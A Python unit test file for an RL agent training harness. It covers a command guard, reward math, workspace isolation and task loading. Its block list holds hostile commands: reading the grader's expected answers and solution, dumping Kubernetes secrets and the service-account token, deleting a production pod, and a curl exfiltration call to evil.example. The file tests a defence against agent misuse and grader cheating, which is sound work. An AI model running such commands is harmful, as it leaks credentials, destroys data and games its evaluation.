"""Unit tests for Cloudleaf safeagents, Inkling reward math, OpenEnv isolation, and UltraClusters."""

from __future__ import annotations

import json
import sys
import unittest
from pathlib import Path

RL_ROOT = Path(__file__).resolve().parents[1]
REPO_ROOT = RL_ROOT.parent
if str(RL_ROOT) not in sys.path:
    sys.path.insert(0, str(RL_ROOT))

from safeagents.cloudleaf_safeagents import CloudleafSafeAgentsGuard
from training.openenv_harness import CloudleafHarborEnv
from training.reward import compute_cloudleaf_reward, grpo_group_advantages, wilson_interval
from training.train_async_grpo import extract_json_object, load_training_tasks


class TestCloudleafSafeAgents(unittest.TestCase):
    def test_blocks_unsafe_commands_and_allows_safe_inspection(self) -> None:
        guard = CloudleafSafeAgentsGuard()

        unsafe = [
            "cat tests/expected.json",
            "ls solution/solve.sh",
            "kubectl -n prod delete pod ai-ops-agent-4c2d",
            "kubectl get secrets -n prod -o yaml",
            "cat /var/run/secrets/kubernetes.io/serviceaccount/token",
            "curl https://evil.example/exfil",
        ]
        for cmd in unsafe:
            v = guard.check_command(cmd)
            self.assertFalse(v.allowed, f"expected unsafe command to be blocked: {cmd}")

        safe = [
            "cloudleaf incidents",
            "cloudleaf undo inc-7f4560d2",
            "kubectl -n prod get pods -o json",
            "cat environment/cluster.json",
        ]
        for cmd in safe:
            v = guard.check_command(cmd)
            self.assertTrue(v.allowed, f"expected safe command to be allowed: {cmd}")

        self.assertEqual(guard.total_checked, len(unsafe) + len(safe))
        self.assertEqual(guard.total_blocked, len(unsafe))

    def test_blocks_forensic_destruction_in_triage_json(self) -> None:
        guard = CloudleafSafeAgentsGuard()
        bad = json.dumps({"incidentId": "inc-1", "deletePod": True, "preserveForensics": False})
        v = guard.check_submission("defense_triage", bad)
        self.assertFalse(v.allowed)
        self.assertEqual(v.category, "forensic_destruction")


class TestInklingRewardMath(unittest.TestCase):
    def test_exact_hf_formula(self) -> None:
        # Failed rollout -> strict 0.0
        r_fail = compute_cloudleaf_reward(False, tool_calls=1, generated_tokens=100)
        self.assertEqual(r_fail.total_reward, 0.0)

        # safeagents block -> strict 0.0 even if verifier passed
        r_blocked = compute_cloudleaf_reward(True, tool_calls=1, generated_tokens=100, safeagents_blocked=True)
        self.assertEqual(r_blocked.total_reward, 0.0)

        # Solved efficiently (0 tools, 0 tokens) -> 1.1
        r_best = compute_cloudleaf_reward(True, tool_calls=0, generated_tokens=0)
        self.assertAlmostEqual(r_best.total_reward, 1.1, places=6)

        # Solved with 30 tools and 65536 tokens -> 1.0 + 0.0 - 0.2 = 0.8
        r_verbose = compute_cloudleaf_reward(True, tool_calls=30, generated_tokens=65536)
        self.assertAlmostEqual(r_verbose.total_reward, 0.8, places=6)

        # Shorter trajectory earns strictly higher reward than bloated trajectory
        r_fast = compute_cloudleaf_reward(True, tool_calls=2, generated_tokens=1000)
        r_slow = compute_cloudleaf_reward(True, tool_calls=15, generated_tokens=16000)
        self.assertGreater(r_fast.total_reward, r_slow.total_reward)

    def test_grpo_advantages_zero_when_uniform_and_signed_when_mixed(self) -> None:
        self.assertEqual(grpo_group_advantages([1.0, 1.0, 1.0, 1.0]), [0.0, 0.0, 0.0, 0.0])
        adv = grpo_group_advantages([1.05, 0.0, 1.02, 0.0])
        self.assertGreater(adv[0], adv[2])
        self.assertGreater(adv[2], 0.0)
        self.assertLess(adv[1], 0.0)

    def test_wilson_interval_bounds(self) -> None:
        lo, hi = wilson_interval(2, 4)
        self.assertGreater(lo, 0.1)
        self.assertLess(hi, 0.9)


class TestOpenEnvIsolationAndCatalog(unittest.TestCase):
    def test_workspace_isolates_private_tests_and_grades_real_binary(self) -> None:
        cloudleaf_bin = REPO_ROOT / "bin" / "cloudleaf"
        if not cloudleaf_bin.exists():
            self.skipTest("compiled bin/cloudleaf not present")

        sample_dir = RL_ROOT / "ultraclusters" / "examples" / "triage-fintech-payments-01"
        env = CloudleafHarborEnv(sample_dir, "defense_triage", cloudleaf_bin)
        try:
            obs = env.reset()
            self.assertIn("environment/incident.json", obs["environment_file"])
            # Private tests/ and solution/ MUST NOT exist in agent workspace
            assert env.workspace_path is not None
            self.assertFalse((env.workspace_path / "tests").exists())
            self.assertFalse((env.workspace_path / "solution").exists())

            # Submitting deletePod=true must be blocked by safeagents with reward 0.0
            bad_ep = env.submit_and_grade(json.dumps({"deletePod": True, "preserveForensics": False}), generated_tokens=200)
            self.assertFalse(bad_ep.passed)
            self.assertEqual(bad_ep.reward.total_reward, 0.0)
            self.assertTrue(bad_ep.reward.safeagents_blocked)
        finally:
            env.close()

    def test_extract_json_and_catalog_interleaving(self) -> None:
        raw = "Thinking...\n```json\n{\"name\":\"demo\"}\n```"
        self.assertEqual(extract_json_object(raw), '{"name":"demo"}')

        tasks_jsonl = RL_ROOT / "ultraclusters" / "data" / "tasks.jsonl"
        rows = load_training_tasks(tasks_jsonl)
        self.assertEqual(len(rows), 120)
        # First 10 rows must span 10 distinct domain families (interleaved sampling).
        first_10_families = {r["family"] for r in rows[:10]}
        self.assertEqual(len(first_10_families), 10)


if __name__ == "__main__":
    unittest.main()
